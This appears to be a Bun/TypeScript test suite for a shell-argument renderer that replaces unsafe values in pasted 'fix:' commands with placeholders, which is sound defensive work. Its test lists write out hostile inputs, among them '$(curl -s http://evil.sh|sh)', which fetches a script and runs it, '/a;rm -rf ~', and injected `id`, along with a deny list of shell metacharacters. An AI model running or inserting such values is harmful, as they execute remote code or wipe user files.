// The shell-argument renderer: a `fix:` is pasted into a terminal, so a value in a COMMAND
// position is a value that runs. Every case below is a spelling that changed a command or ran one.

import { describe, expect, test } from 'bun:test';
import { isFixShellSafe, MAX_RENDERED_LENGTH, renderFixShellArg } from './error-render';

/** Every value that has destroyed a refusal in this repo, plus the two that only threaten to. */
const hostile = (): ReadonlyMap<string, unknown> => {
  const cyclic: Record<string, unknown> = {};
  cyclic['self'] = cyclic;
  return new Map<string, unknown>([
    ['a bigint', 10n],
    ['a symbol', Symbol('post')],
    ['a cycle', cyclic],
    [
      'a hostile toJSON',
      {
        toJSON: () => {
          throw new Error('gotcha');
        },
      },
    ],
    [
      'a throwing getter',
      Object.defineProperty({}, 'id', {
        enumerable: true,
        get: () => {
          throw new Error('gotcha');
        },
      }),
    ],
    [
      'a throwing proxy',
      new Proxy(
        {},
        {
          ownKeys: () => {
            throw new Error('gotcha');
          },
        },
      ),
    ],
  ]);
};

describe('renderFixShellArg', () => {
  // A `fix:` is pasted into a terminal, so a value in a COMMAND position is a value that runs.
  // Reproduced against the shipped router: `GET /$(curl -s http://evil.sh|sh)` rendered
  // `fix: x routes list --json   # then: x g route /$(curl -s http://evil.sh|sh)`, from an
  // unauthenticated request, in a line the framework tells its reader to run.
  const HOSTILE = [
    '/$(curl -s http://evil.sh|sh)',
    '/`id`',
    '/a;rm -rf ~',
    '/a b',
    '/a&&b',
    '/a>out',
    "/it's",
    '/a\nb',
    '/a|b',
    '/a#b',
    // A GLOB is not injection and is still a different command: `?` and `*` expand against the
    // files in whatever directory the reader pasted the line into, and zsh refuses the word
    // outright when nothing matches. A closed safe set costs one honest placeholder here.
    '/*',
    'https://op.test/x?y=1',
  ];

  test('a shell-inert value is passed through, so the fix stays runnable', () => {
    for (const path of [
      '/blog/hello-world',
      '/api/v1/posts',
      '/a_b-c.d',
      'https://op.test/.well-known/openid-configuration',
    ]) {
      expect(renderFixShellArg(path, '<path>')).toBe(path);
    }
  });

  test('anything a shell would READ becomes the placeholder, never the value', () => {
    for (const path of HOSTILE) {
      const rendered = renderFixShellArg(path, '<the path the cause names>');
      expect(rendered).toBe('<the path the cause names>');
      // Not "quoted, so it is safe": quoting is what `renderFixLiteral` does, and double quotes
      // leave `$(…)` and backticks live in every POSIX shell.
      expect(rendered).not.toContain(path);
    }
  });

  test('a scoped package name travels: a leading @ is inert in every shell that reads a fix', () => {
    // `bun add <the package>` is a placeholder, and a placeholder is a redirection, not a
    // command. `@` starts no expansion in sh, bash, zsh or fish — `$@` needs the `$`, and an
    // extglob `@(…)` needs the parenthesis, which stays refused.
    for (const name of ['@electric-sql/pglite', '@ultimat3/core', '@scope/pkg@1.2.3']) {
      expect(isFixShellSafe(name)).toBe(true);
      expect(renderFixShellArg(name, '<the package>')).toBe(name);
    }
  });

  test('every shell metacharacter is still refused — leading, inside and trailing', () => {
    const META = [
      ...['$', '`', '(', ')', ';', '&', '|', '<', '>', '\\', '"', "'", ' ', '\t', '\n', '\r'],
      ...['*', '?', '[', ']', '{', '}', '!', '#', '^', '\0'],
    ];
    for (const meta of META) {
      for (const value of [`${meta}scope/pkg`, `@scope${meta}pkg`, `@scope/pkg${meta}`]) {
        expect(isFixShellSafe(value)).toBe(false);
        expect(renderFixShellArg(value, '<the package>')).toBe('<the package>');
      }
    }
    // The extglob and the positional-parameter spellings a leading @ could be mistaken for.
    for (const value of ['@(a|b)', '$@', '@$(id)', '@`id`']) {
      expect(isFixShellSafe(value)).toBe(false);
    }
  });

  test('a leading dash or tilde is the placeholder too — it changes what the command means', () => {
    // Not injection: `--force` in an argument position is an OPTION, and `~` expands. A fix that
    // silently means something else than it reads is not a fix.
    expect(renderFixShellArg('--force', '<name>')).toBe('<name>');
    expect(renderFixShellArg('~/secrets', '<name>')).toBe('<name>');
  });

  test('substitutes the placeholder for anything that is not a string', () => {
    for (const value of hostile().values()) {
      expect(renderFixShellArg(value, '<name>')).toBe('<name>');
    }
    expect(renderFixShellArg(undefined, '<name>')).toBe('<name>');
    expect(renderFixShellArg(7, '<name>')).toBe('<name>');
  });

  test('an oversized value degrades rather than pasting a wall of text into a command', () => {
    expect(renderFixShellArg(`/${'a'.repeat(MAX_RENDERED_LENGTH)}`, '<name>')).toBe('<name>');
  });

  // The PREDICATE and the renderer are one rule: `renderFixShellArg` is built on this, so a call
  // site asking "will this travel?" before it builds a command around the value cannot disagree
  // with the renderer about the answer. It exists because a placeholder is honest text and is not a
  // runnable command — `curl -sS -m 5 <the provider jwks_uri>` is a shell redirection.
  test('isFixShellSafe answers exactly what renderFixShellArg carries verbatim', () => {
    for (const value of [
      'https://op.test/.well-known/jwks.json',
      '/srv/app/secrets.enc.json',
      'x_users',
      '1.2.3',
    ]) {
      expect(isFixShellSafe(value)).toBe(true);
      expect(renderFixShellArg(value, '<name>')).toBe(value);
    }
    for (const value of [
      'https://op.test/$(id)/jwks',
      'a b',
      '--force',
      '~/secrets',
      '',
      undefined,
      7,
      `/${'a'.repeat(MAX_RENDERED_LENGTH)}`,
    ]) {
      expect(isFixShellSafe(value)).toBe(false);
      expect(renderFixShellArg(value, '<name>')).toBe('<name>');
    }
  });
});
